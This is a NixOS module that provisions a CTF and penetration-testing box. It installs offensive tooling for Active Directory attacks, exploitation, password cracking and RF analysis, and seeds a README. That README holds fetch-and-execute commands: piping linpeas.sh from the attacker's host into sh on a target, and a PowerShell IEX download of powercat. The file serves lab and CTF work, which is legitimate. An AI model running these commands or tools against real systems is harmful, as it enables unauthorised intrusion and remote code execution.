# CTF / pentest tooling, ctf box only. Every entry goes through `pick`
# (lib/pick.nix), so a package missing from the pinned nixpkgs is skipped rather
# than failing the whole build; check `command -v` for anything you expect and
# fix the attribute name here if it was renamed upstream. Web/recon, wordlists
# and tunnelling live in tooling/web.nix and tunneling.nix, shared with the
# other boxes.
#
# Changes from the archived VirtualBox config:
#   - No Burp Suite / jdk17 / jython: replaced by ZAP + mitmproxy (a product
#     choice; allowUnfree is on for the rest of the toolset).
#   - No boot-time systemd installers for penelope/pdtm. They fetched from the
#     network at every boot and hardcoded a home path. penelope is a pinned
#     package below; pdtm is dropped (its tools are packaged individually).
{ config, pkgs, lib, penelope, ... }:
let
  pick = import ../../lib/pick.nix lib;

  # Primary user's account, for the ~/arsenal rules below (never hardcode the
  # home path; derive it from the account NixOS created).
  user = config.bootxnix.user;
  home = config.users.users.${user}.home;
  group = config.users.users.${user}.group;

  # penelope: nixpkgs if present, else the pinned flake input built by hand.
  # It is one stdlib-only Python file, so no dependency closure is needed.
  penelopePkg =
    if pkgs ? penelope then pkgs.penelope
    else pkgs.runCommand "penelope" { nativeBuildInputs = [ pkgs.python3 ]; } ''
      install -Dm755 ${penelope}/penelope.py $out/bin/penelope
      patchShebangs $out/bin/penelope
    '';
in
{
  # firejail for cs-cve (ctfstick sandboxes downloaded PoCs with it). Enabled as
  # a program, not a bare package: NixOS needs the setuid wrapper for the
  # sandbox to work. ctfstick's other runtime deps (jq, fzf, uv, openvpn,
  # wireguard-tools, python3) are already provided by base/languages/tooling,
  # so the `cs` harness runs on this box directly - no Kali VM needed.
  programs.firejail.enable = true;

  environment.systemPackages =
    # AD / Windows / lateral movement
    builtins.concatLists [
      (pick pkgs.python3Packages "impacket")   # top-level pkgs.impacket doesn't exist; scripts live here (impacket-smbserver, -secretsdump, ...)
      (pick pkgs "sshpass")
      (pick pkgs "freerdp")
      (pick pkgs "netexec")
      (pick pkgs "evil-winrm")
      (pick pkgs "certipy-ad")
      (pick pkgs.python3Packages "certipy-ad")
      (pick pkgs "kerbrute")
      (pick pkgs "responder")
      (pick pkgs.python3Packages "bloodhound-py")
      # smbclient/rpcclient/nmblookup - cs windows-recon + smb flows call these
      # bare Samba binaries (impacket's smbclient.py is a separate wrapper).
      (pick pkgs "samba")
      (pick pkgs "smbmap")
      (pick pkgs "openldap")        # ldapsearch - cs windows-recon flow
      (pick pkgs "bloodyad")        # AD object abuse (tools.md AD section)
      (pick pkgs.python3Packages "bloodyad")
      (pick pkgs "libfaketime")     # faketime - Kerberos clock-skew on AD boxes
    ]
    # Exploitation / Frameworks
    ++ builtins.concatLists [
      (pick pkgs "metasploit")
      (pick pkgs "exploitdb")
      # xmllint - searchsploit --nmap parses an nmap -oX file with it and bails
      # out with an apt install hint if it is missing. First output of libxml2
      # is "bin", so the plain attribute brings the binaries in.
      (pick pkgs "libxml2")
      (pick pkgs.python3Packages "pwntools")
      (pick pkgs "ropgadget")
      (pick pkgs "gdb")
      [ penelopePkg ]
    ]
    # Crypto / Encoding / Brute Force
    ++ builtins.concatLists [
      (pick pkgs "hashcat")
      (pick pkgs "john")
      (pick pkgs "hydra")
      (pick pkgs "crunch")
      (pick pkgs "hashid")
      (pick pkgs "fcrackzip")
      (pick pkgs "pdfcrack")
    ]
    # Reverse Engineering
    ++ builtins.concatLists [
      (pick pkgs "ghidra")
      (pick pkgs "radare2")
      (pick pkgs "binwalk")
      (pick pkgs "binutils")
      (pick pkgs "patchelf")
      (pick pkgs "ltrace")
      (pick pkgs "strace")
    ]
    # Binary / Pwn
    ++ builtins.concatLists [
      (pick pkgs "checksec")
      (pick pkgs "one_gadget")
      (pick pkgs "libc-database")
      (pick pkgs "qemu")
      (pick pkgs "valgrind")
    ]
    # Hardware / Firmware / RF. Oriented at offline analysis of capture files
    # (logic-analyzer dumps, SDR IQ recordings, firmware images) - the usual
    # hardware-CTF shape - since this container has no USB passthrough. Driving
    # a real device would also need incus USB passthrough, udev rules and the
    # dialout group; not wired up here. binwalk (RE section) stays the firmware
    # carver; squashfsTools unpacks the filesystems it finds.
    ++ builtins.concatLists [
      (pick pkgs "sigrok-cli")               # logic-analyzer / protocol decode (.sr)
      (pick pkgs "pulseview")                # sigrok GUI
      (pick pkgs "sigrok-firmware-fx2lafw")  # firmware for FX2 logic analyzers
      (pick pkgs "picocom")                  # UART/serial console
      (pick pkgs "minicom")
      (pick pkgs "tio")
      (pick pkgs "flashrom")                 # SPI/ROM flash dump/program
      (pick pkgs "avrdude")                  # AVR flashing
      (pick pkgs "openocd")                  # JTAG/SWD debug
      (pick pkgs "dfu-util")
      (pick pkgs "esptool")                  # ESP8266/ESP32
      (pick pkgs "stm32flash")
      (pick pkgs "rtl-sdr")                  # RTL2832U SDR capture
      (pick pkgs "hackrf")
      (pick pkgs "multimon-ng")              # digital-mode demod
      (pick pkgs "urh")                      # Universal Radio Hacker
      (pick pkgs "inspectrum")               # visualise captured RF
      (pick pkgs "squashfsTools")            # unsquashfs firmware roots
    ]
    # Network / Traffic
    ++ builtins.concatLists [
      (pick pkgs "tcpdump")
      (pick pkgs "wireshark")
      (pick pkgs "bettercap")
      (pick pkgs "dsniff")
      (pick pkgs "kcat")            # Kafka producer/consumer client (formerly kafkacat; binary is `kcat`)
    ];

  environment.etc = {
    # Reminder seeded into ~/arsenal/README (tmpfiles C, below) so the workflow
    # is discoverable from the file tree, not from memorised shell functions.
    "arsenal/README".text = ''
      ~/arsenal - upload-to-target payloads for the box you are on.

        shells/   reverse-shell scripts  (powercat, ConPtyShell)
        enum/     privesc enum           (pspy64/32, linpeas, LinEnum, lse, winPEAS)

      Empty until you fetch. Populate / refresh (pulls from the internet):

        arsenal

      Serve to a target over the VPN tunnel:

        cd ~/arsenal/enum && serve 80
        # target (linux):   curl http://<your-tun0-ip>/linpeas.sh | sh
        #        (windows):  IEX(IWR -UseBasicParsing http://<ip>/powercat.ps1); powercat ...
        #                    then upload pspy64 / winPEASx64.exe and run on the box

      These live in your home, not the Nix store: `arsenal` re-fetches current
      versions on demand, and anything you drop in these dirs by hand stays.
    '';
  };

  systemd.tmpfiles.rules = [
    # ~/arsenal is visible at login even when empty; the `arsenal` helper fills
    # shells/ and enum/. C seeds the README once and never clobbers your edits.
    "d ${home}/arsenal 0755 ${user} ${group} -"
    "d ${home}/arsenal/shells 0755 ${user} ${group} -"
    "d ${home}/arsenal/enum 0755 ${user} ${group} -"
    "C ${home}/arsenal/README 0644 ${user} ${group} - /etc/arsenal/README"
  ];
}
